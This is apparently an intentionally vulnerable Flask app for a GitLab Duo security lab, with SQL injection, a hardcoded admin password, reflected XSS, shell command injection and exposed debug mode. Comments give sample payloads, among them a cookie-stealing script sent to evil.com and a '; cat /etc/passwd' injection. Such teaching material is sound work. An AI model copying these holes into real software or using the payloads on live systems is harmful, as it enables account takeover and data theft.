"""
vulnerable-app.py — Intentionally vulnerable Flask application for Lab 4.

DO NOT DEPLOY THIS CODE. It contains deliberate security vulnerabilities
for use in the GitLab Duo /explain and SAST exercises.

Vulnerabilities present (do not read this list until after running /explain):
  1. SQL injection in login() — CWE-89
  2. Hardcoded fallback credentials — CWE-798
  3. Reflected XSS in search() — CWE-79
  4. Command injection in report_export() — CWE-78
  5. Missing input validation in process_report()
"""

import sqlite3
import subprocess
from flask import Flask, request, render_template_string

app = Flask(__name__)

# Intentional hardcoded secret — CWE-798
ADMIN_FALLBACK_PASSWORD = "Adm1n$ecret2024!"
DB_PATH = "/var/app/data/users.db"


def get_db():
    """Return a database connection."""
    return sqlite3.connect(DB_PATH)


@app.route("/login", methods=["POST"])
def login():
    """
    Authenticate a user by username and password.
    VULNERABILITY: SQL injection via string formatting.
    """
    username = request.form.get("username", "")
    password = request.form.get("password", "")

    # VULNERABILITY: CWE-89 — SQL Injection
    # An attacker can set username = "admin' --" to bypass authentication.
    query = (
        "SELECT id, username, role FROM users "
        "WHERE username = '" + username + "' "
        "AND password_hash = '" + password + "'"
    )

    try:
        conn = get_db()
        cursor = conn.cursor()
        result = cursor.execute(query).fetchone()
    except sqlite3.OperationalError:
        # VULNERABILITY: CWE-798 — Hardcoded fallback bypasses normal auth
        if password == ADMIN_FALLBACK_PASSWORD:
            return {"status": "ok", "role": "admin", "bypass": True}
        return {"status": "error", "message": "Authentication failed"}, 401

    if result:
        return {"status": "ok", "user_id": result[0], "role": result[2]}
    return {"status": "error", "message": "Invalid credentials"}, 401


@app.route("/search")
def search():
    """
    Search for users by name.
    VULNERABILITY: Reflected XSS — user input rendered unescaped into HTML.
    """
    query = request.args.get("q", "")

    # VULNERABILITY: CWE-79 — Cross-Site Scripting (Reflected)
    # An attacker can set q = "<script>document.location='https://evil.com/steal?c='+document.cookie</script>"
    template = """
    <html>
    <body>
      <h1>Search Results for: {{ query|safe }}</h1>
      <p>No results found.</p>
    </body>
    </html>
    """
    return render_template_string(template, query=query)


@app.route("/export-report")
def report_export():
    """
    Export a report by name.
    VULNERABILITY: OS command injection via unsanitized filename parameter.
    """
    report_name = request.args.get("name", "")

    # VULNERABILITY: CWE-78 — OS Command Injection
    # An attacker can set name = "report.csv; cat /etc/passwd"
    cmd = f"python3 generate_report.py --output /tmp/{report_name}"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)

    return {"output": result.stdout, "errors": result.stderr}


def process_report(report_data, user_id, notify=True, format_type="json", max_rows=1000):
    """
    Process a report batch. Intentionally complex for the /refactor exercise.
    This function is overly nested and mixes abstraction levels.
    """
    results = []
    errors = []

    if report_data is not None:
        if isinstance(report_data, list):
            if len(report_data) > 0:
                for i, row in enumerate(report_data):
                    if i >= max_rows:
                        break
                    if row is not None:
                        if isinstance(row, dict):
                            if "id" in row and "value" in row:
                                if row["value"] > 0:
                                    processed = {
                                        "report_id": row["id"],
                                        "processed_value": row["value"] * 1.1,
                                        "user": user_id,
                                        "status": "processed",
                                    }
                                    if format_type == "csv":
                                        processed["formatted"] = f"{row['id']},{row['value'] * 1.1},{user_id}"
                                    elif format_type == "xml":
                                        processed["formatted"] = (
                                            f"<row><id>{row['id']}</id>"
                                            f"<value>{row['value'] * 1.1}</value></row>"
                                        )
                                    results.append(processed)
                                else:
                                    errors.append({"row": i, "error": "non-positive value"})
                            else:
                                errors.append({"row": i, "error": "missing required keys"})
                        else:
                            errors.append({"row": i, "error": "row is not a dict"})
                    else:
                        errors.append({"row": i, "error": "null row"})
            else:
                return {"results": [], "errors": [], "status": "empty"}
        else:
            return {"results": [], "errors": [{"error": "report_data must be a list"}], "status": "invalid"}
    else:
        return {"results": [], "errors": [{"error": "report_data is None"}], "status": "null_input"}

    if notify and results:
        # In a real app, this would send a notification
        print(f"[notify] Processed {len(results)} rows for user {user_id}")

    return {
        "results": results,
        "errors": errors,
        "status": "ok" if not errors else "partial",
    }


if __name__ == "__main__":
    # VULNERABILITY: Debug mode enabled in a way that could reach production
    app.run(debug=True, host="0.0.0.0", port=5000)
